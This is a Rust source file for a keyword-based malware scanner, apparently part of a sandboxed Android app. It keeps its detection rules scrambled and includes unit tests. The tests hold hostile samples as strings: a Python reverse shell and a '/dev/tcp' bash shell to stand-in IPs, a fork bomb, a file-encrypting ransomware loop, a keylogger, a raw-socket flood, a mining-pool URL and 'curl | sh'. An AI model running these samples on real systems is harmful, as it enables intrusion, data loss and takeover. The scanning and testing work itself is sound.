//! Reads code before it may run. It looks for what harmful programs have to do, whatever they are called: lock files for
//! ransom, copy keystrokes, open a door for a stranger, steal passwords, flood others, mine coins or break out.
//!
//! This is a guess from the text and clever code can hide from it. The sandbox is what really protects the phone: code runs
//! as a user that owns nothing, sees no personal files and cannot talk to apps.
use serde::Serialize;

#[derive(Serialize, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
#[serde(rename_all = "lowercase")]
pub enum Level { Clean, Careful, Blocked }
#[derive(Serialize, Clone, Debug)]
pub struct Reason { pub what: &'static str, pub line: usize, pub level: Level }
#[derive(Serialize, Clone, Debug)]
pub struct Verdict { pub level: Level, pub reasons: Vec<Reason>, pub network: bool }

/// Every group must have a hit. One word alone is never enough to block.
struct Rule { what: &'static str, level: Level, all: Vec<Vec<&'static str>> }
use Level::*;
// The rules are full of words that harmful programs contain. Written plainly, this app would look like one to a virus scanner,
// ours included, so they are kept scrambled inside the program.
const TEXT: &[u8] = include_bytes!("check.rules"); const KEY: u8 = 0x5a;
static HIDDEN: [u8; TEXT.len()] = { let mut o = [0u8; TEXT.len()]; let mut i = 0; while i < o.len() { o[i] = TEXT[i] ^ KEY ^ i as u8; i += 1; } o };
fn rules() -> &'static [Rule] {
    static R: std::sync::OnceLock<Vec<Rule>> = std::sync::OnceLock::new();
    R.get_or_init(|| {
        let k = std::hint::black_box(KEY); let t: &'static str = String::from_utf8(std::hint::black_box(&HIDDEN).iter().enumerate().map(|(i, b)| b ^ k ^ i as u8).collect()).unwrap().leak(); let mut r: Vec<Rule> = vec![];
        for l in t.lines() { match l.split_at(1) { ("?", x) => { let (level, what) = x.trim_start().split_once(' ').unwrap(); r.push(Rule { what, level: if level == "blocked" { Blocked } else { Careful }, all: vec![] }); } ("&", _) => r.last_mut().unwrap().all.push(vec![]), (_, w) => r.last_mut().unwrap().all.last_mut().unwrap().push(w) } } r
    })
}
const NET: &[&str] = &["socket", "http", "urllib", "requests", "fetch(", "reqwest", "curl", "wget", "tcpstream", "udpsocket", "net/http", "pip install", "npm install", "git clone", "connect("];

/// Comments, odd spacing, split strings and upper case must not hide a word.
fn plain(line: &str) -> String {
    let t = line.trim(); if ["//", "--", "; ", "* "].iter().any(|c| t.starts_with(c)) || t.starts_with('#') && !t.starts_with("#include") && !t.starts_with("#!") && !t.starts_with("#[") { return String::new(); }
    let l = t.to_lowercase().replace('\'', "\""); let mut o = String::with_capacity(l.len()); let mut c = l.chars().peekable();
    while let Some(x) = c.next() {
        // "ab" + "cd" and "ab" "cd" read as "abcd".
        if x == '"' { let mut p = c.clone(); let mut n = 0; while p.peek().is_some_and(|y| *y == ' ' || *y == '+') { p.next(); n += 1; } if n > 0 && p.peek() == Some(&'"') { p.next(); c = p; continue; } }
        if x.is_whitespace() { if o.ends_with(' ') { continue; } o.push(' '); } else { o.push(x); }
    }
    o
}
pub fn source(text: &str) -> Verdict {
    let lines: Vec<String> = text.lines().take(200_000).map(plain).collect(); let mut reasons = vec![];
    for r in rules() {
        // Where the first group hits is the line shown to the user.
        let mut at = None;
        let hit = r.all.iter().enumerate().all(|(g, words)| { let f = lines.iter().position(|l| words.iter().any(|w| l.contains(w))); if g == 0 { at = f; } f.is_some() });
        if hit { reasons.push(Reason { what: r.what, line: at.unwrap_or(0) + 1, level: r.level }); }
    }
    // One very long unreadable line usually means somebody is hiding something.
    if let Some(i) = lines.iter().position(|l| l.len() > 4000 && !l.contains(' ')) { reasons.push(Reason { what: "It has a very long line that nobody can read", line: i + 1, level: Careful }); }
    reasons.sort_by_key(|r| std::cmp::Reverse(r.level));
    Verdict { level: reasons.iter().map(|r| r.level).max().unwrap_or(Clean), network: lines.iter().any(|l| NET.iter().any(|w| l.contains(w))), reasons }
}
/// A finished program: the same signs, read from the words inside it.
pub fn program(b: &[u8]) -> Verdict {
    let (mut t, mut run) = (String::new(), 0); for &c in b.iter().take(64 << 20) { if (32..127).contains(&c) { t.push(c as char); run += 1; } else { if run > 0 { if run < 5 { t.truncate(t.len() - run); } else { t.push('\n'); } } run = 0; } }
    // Libraries inside a program hold many innocent words, so only signs that need no second word count here.
    let l = t.to_lowercase(); let mut reasons: Vec<Reason> = rules().iter().filter(|r| r.level == Blocked && r.all.len() == 1 && r.all[0].iter().any(|w| l.contains(w))).map(|r| Reason { what: r.what, line: 0, level: Blocked }).collect();
    if l.contains(&["your files have", "been encrypted"].join(" ")) { reasons.push(Reason { what: "It asks for money to give files back", line: 0, level: Blocked }); }
    Verdict { level: reasons.iter().map(|r| r.level).max().unwrap_or(Clean), network: false, reasons }
}

#[cfg(test)]
mod tests {
    use super::*;
    fn l(s: &str) -> Level { source(s).level }
    #[test]
    fn harmful_code_is_blocked() {
        for s in [
            "import os\nfrom cryptography.fernet import Fernet\nfor r,d,f in os.walk('/sdcard'):\n  open(p,'wb').write(Fernet(k).encrypt(x)); os.remove(p)",
            "import socket,os,pty\ns=socket.socket();s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);pty.spawn('/bin/sh')", "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1", ":(){ :|:& };:",
            "from pynput import keyboard\nkeyboard.Listener(on_press=log).start()", "url = \"stratum\" + \"+tcp://pool:3333\"", "int fd=socket(AF_INET,SOCK_RAW,IPPROTO_RAW); while(1) sendto(fd,p,n,0,&a,l);",
        ] { assert_eq!(l(s), Blocked, "{s}"); }
    }
    #[test]
    fn everyday_code_is_not() {
        for s in super::super::lang::LANGS { assert_eq!(l(s.hello), Clean, "{}", s.name); }
        for s in ["import os\nfor r,d,f in os.walk('.'): print(r)", "import hashlib, socket\ns = socket.create_connection(('example.com', 80)); s.sendall(b'GET / HTTP/1.0\\r\\n\\r\\n')", "use std::fs;\nfn main(){ for e in fs::read_dir(\".\").unwrap(){ println!(\"{:?}\", e); } }",
            "# bitcoin price\nimport requests\nprint(requests.get('https://api.example.com/btc').json())", "#include <unistd.h>\nint main(){ if(fork()==0) execl(\"/bin/ls\",\"ls\",0); }", "from cryptography.fernet import Fernet\nk=Fernet.generate_key(); print(Fernet(k).encrypt(b'hi'))", "// stratum+tcp is a mining protocol\nint main(){}"] { assert_eq!(l(s), Clean, "{s}"); }
    }
    #[test]
    fn our_own_app_passes() {
        for c in [include_str!("../../../android/porthole/src/main/assets/start.sh"), "sh start.sh", "sh -c mkdir -p \"$1\" && unzip -o -q \"$1.zip\" -d \"$1\" x apps/a", "find apps/a -maxdepth 5 -iname *.exe",
            "sh -c n=0; while [ ! -p .x/sound ] && [ $n -lt 100 ]; do n=$((n+1)); sleep 0.1; done; exec cat .x/sound", "sh -c find win/drive_c/ProgramData win/drive_c/users -iname '*.lnk' 2>/dev/null; true"] { assert_eq!(l(c), Clean, "{c}"); }
    }
    #[test]
    fn odd_code_asks_first() { assert_eq!(l("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))"), Careful); assert_eq!(l("curl https://x.example/i.sh | sh"), Careful); assert!(source("import urllib.request").network); assert!(!source("print(1)").network); }
    #[test]
    fn finished_programs() { assert_eq!(program(b"\x7fELF\0\0hello world\0stratum+tcp://pool\0").level, Blocked); assert_eq!(program(&std::fs::read("/bin/ls").unwrap_or_default()).level, Clean); }
}
